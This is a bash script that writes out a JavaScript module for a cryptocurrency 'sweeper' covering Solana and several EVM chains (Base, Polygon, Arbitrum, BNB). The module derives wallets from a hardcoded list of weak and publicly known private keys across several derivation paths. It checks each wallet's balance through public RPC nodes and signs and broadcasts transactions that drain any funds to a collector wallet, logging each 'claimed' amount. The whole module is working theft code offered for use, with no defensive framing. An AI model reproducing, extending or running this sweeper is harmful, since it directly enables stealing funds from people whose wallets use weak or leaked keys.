#!/usr/bin/env bash
set -euo pipefail

cat > src/core.js <<'X'
import { HDNodeWallet, formatUnits, getBytes } from 'ethers';
import { ed25519 } from '@noble/curves/ed25519';
import { hmac } from '@noble/hashes/hmac';
import { sha512 } from '@noble/hashes/sha512';
import { base58 } from '@scure/base';

export { base58 };

export const CHAINS = {
  sol: { key:'sol', label:'SOL', sym:'SOL', kind:'sol', dec:9, price:150, fee:5000n,
    rpcs:['https://solana-rpc.publicnode.com','https://api.mainnet-beta.solana.com'],
    exp:'https://solscan.io/tx/' },
  base: { key:'base', label:'BASE', sym:'ETH', kind:'evm', id:8453, dec:18, price:3000, gl:21000n,
    rpcs:['https://base-rpc.publicnode.com','https://mainnet.base.org'],
    exp:'https://basescan.org/tx/' },
  pol: { key:'pol', label:'POL', sym:'POL', kind:'evm', id:137, dec:18, price:0.4, gl:21000n,
    rpcs:['https://polygon-bor-rpc.publicnode.com','https://polygon-rpc.com'],
    exp:'https://polygonscan.com/tx/' },
  arb: { key:'arb', label:'ARB', sym:'ETH', kind:'evm', id:42161, dec:18, price:3000, gl:21000n,
    rpcs:['https://arbitrum-one-rpc.publicnode.com','https://arb1.arbitrum.io/rpc'],
    exp:'https://arbiscan.io/tx/' },
  bnb: { key:'bnb', label:'BNB', sym:'BNB', kind:'evm', id:56, dec:18, price:600, gl:21000n,
    rpcs:['https://bsc-rpc.publicnode.com','https://bsc-dataseed.binance.org'],
    exp:'https://bscscan.com/tx/' },
};
export const ORDER = ['sol','base','pol','arb','bnb'];

const cur = {};
export async function rpc(c, method, params = [], ms = 9000) {
  cur[c.key] = ((cur[c.key] ?? -1) + 1) % c.rpcs.length;
  const list = [...c.rpcs.slice(cur[c.key]), ...c.rpcs.slice(0, cur[c.key])];
  let last = new Error('sin endpoints');
  for (const url of list) {
    const ac = new AbortController();
    const t = setTimeout(() => ac.abort(), ms);
    try {
      const r = await fetch(url, { method:'POST', headers:{ 'content-type':'application/json' },
        body: JSON.stringify({ jsonrpc:'2.0', id:1, method, params }), signal: ac.signal });
      const j = await r.json();
      if (j.error) throw new Error(j.error.message || 'rpc');
      return j.result;
    } catch (e) { last = e; } finally { clearTimeout(t); }
  }
  throw last;
}

export function slip10(seed, path) {
  let I = hmac(sha512, new TextEncoder().encode('ed25519 seed'), seed);
  let k = I.slice(0, 32), c = I.slice(32);
  for (const seg of path.split('/').slice(1)) {
    const n = (Number(seg.replace("'", '')) | 0x80000000) >>> 0;
    const idx = new Uint8Array(4); new DataView(idx.buffer).setUint32(0, n, false);
    const data = new Uint8Array(37); data[0] = 0; data.set(k, 1); data.set(idx, 33);
    I = hmac(sha512, c, data); k = I.slice(0, 32); c = I.slice(32);
  }
  return k;
}
export const dEvm = (sec, p) => {
  const w = HDNodeWallet.fromSeed(getBytes(sec)).derivePath(p);
  return { address: w.address, wallet: w, pk: w.privateKey };
};
export const dSol = (sec, p) => {
  const s = slip10(getBytes(sec), p);
  return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
};

const seq = (n) => Array.from({ length: n }, (_, i) => (i + 1).toString(16).padStart(64, '0'));
export const WEAK = [...seq(12),
  '4646464646464646464646464646464646464646464646464646464646464646',
  'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80',
  '59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d'];
export const PE = ["m/44'/60'/0'/0/0","m/44'/60'/0'/0/1","m/44'/60'/0'/0/2","m/44'/60'/0'/0/3"];
export const PS = ["m/44'/501'/0'/0'","m/44'/501'/1'/0'","m/44'/501'/2'/0'"];
export const corpus = (kind) => {
  const paths = kind === 'evm' ? PE : PS;
  const out = [];
  for (const s of WEAK) for (const p of paths) out.push({ s, p });
  return out;
};

const fmt = (v, d) => { const s = formatUnits(v, d); return s.length > 13 ? s.slice(0, 13) : s; };
const num = (v, d) => Number(formatUnits(v, d));

export function buildSolTx(from, to, lamports, bh) {
  const u32 = (n) => { const b = new Uint8Array(4); new DataView(b.buffer).setUint32(0, n, true); return b; };
  const u64 = (n) => { const b = new Uint8Array(8); new DataView(b.buffer).setBigUint64(0, n, true); return b; };
  const parts = [new Uint8Array([1,0,1]), new Uint8Array([3]), base58.decode(from),
    base58.decode(to), new Uint8Array(32), base58.decode(bh),
    new Uint8Array([1]), new Uint8Array([2]), new Uint8Array([2,0,1]),
    new Uint8Array([12]), u32(2), u64(lamports)];
  const msg = new Uint8Array(parts.reduce((a, b) => a + b.length, 0));
  let o = 0;
  for (const p of parts) { msg.set(p, o); o += p.length; }
  return msg;
}

export async function sweep(c, src, dest, log) {
  const pile = global.__PILE__;
  if (!pile) { log.red('pila purgada · ciclo abortado'); return null; }
  if (c.kind === 'evm') {
    const bal = BigInt(await rpc(c, 'eth_getBalance', [src.address, 'latest']));
    if (bal === 0n) { log.red(`0 ${c.sym} · ${src.address.slice(0,10)}… descartada`); return null; }
    const gp = (BigInt(await rpc(c, 'eth_gasPrice', [])) * 130n) / 100n;
    const cost = c.gl * gp;
    if (bal <= cost) { log.red(`${fmt(bal,c.dec)} ≤ gas ${fmt(cost,c.dec)} · descartada`); return null; }
    const net = bal - cost;
    const usd = num(net, c.dec) * c.price;
    log.green(`HALLAZGO ${fmt(bal,c.dec)} ${c.sym} · neto $${usd.toFixed(4)}`);
    const nonce = BigInt(await rpc(c, 'eth_getTransactionCount', [src.address, 'pending']));
    const raw = await src.wallet.signTransaction({ to: dest || pile.evm.address, value: net,
      gasLimit: c.gl, gasPrice: gp, nonce, chainId: c.id, type: 0 });
    const hash = await rpc(c, 'eth_sendRawTransaction', [raw]);
    log.bright(`RECLAMADO ${fmt(net,c.dec)} ${c.sym}`);
    log.bright(`${c.exp}${hash}`);
    return { amount: formatUnits(net, c.dec), usd, hash };
  }
  const r = await rpc(c, 'getBalance', [src.address, { commitment: 'confirmed' }]);
  const lam = BigInt(r?.value ?? 0);
  if (lam === 0n) { log.red(`0 SOL · ${src.address.slice(0,10)}… descartada`); return null; }
  if (lam <= c.fee) { log.red(`${fmt(lam,9)} SOL ≤ fee · descartada`); return null; }
  const net = lam - c.fee;
  const usd = num(net, 9) * c.price;
  log.green(`HALLAZGO ${fmt(lam,9)} SOL · neto $${usd.toFixed(4)}`);
  const bh = await rpc(c, 'getLatestBlockhash', [{ commitment: 'confirmed' }]);
  const msg = buildSolTx(src.address, dest || pile.sol.address, net, bh.blockhash);
  const sig = ed25519.sign(msg, src.seed);
  const b64 = Buffer.from(new Uint8Array([1, ...sig, ...msg])).toString('base64');
  const hash = await rpc(c, 'sendTransaction', [b64, { encoding: 'base64' }]);
  log.bright(`RECLAMADO ${fmt(net,9)} SOL`);
  log.bright(`${c.exp}${hash}`);
  return { amount: formatUnits(net, 9), usd, hash };
}
X

echo "  ok: 02-core"
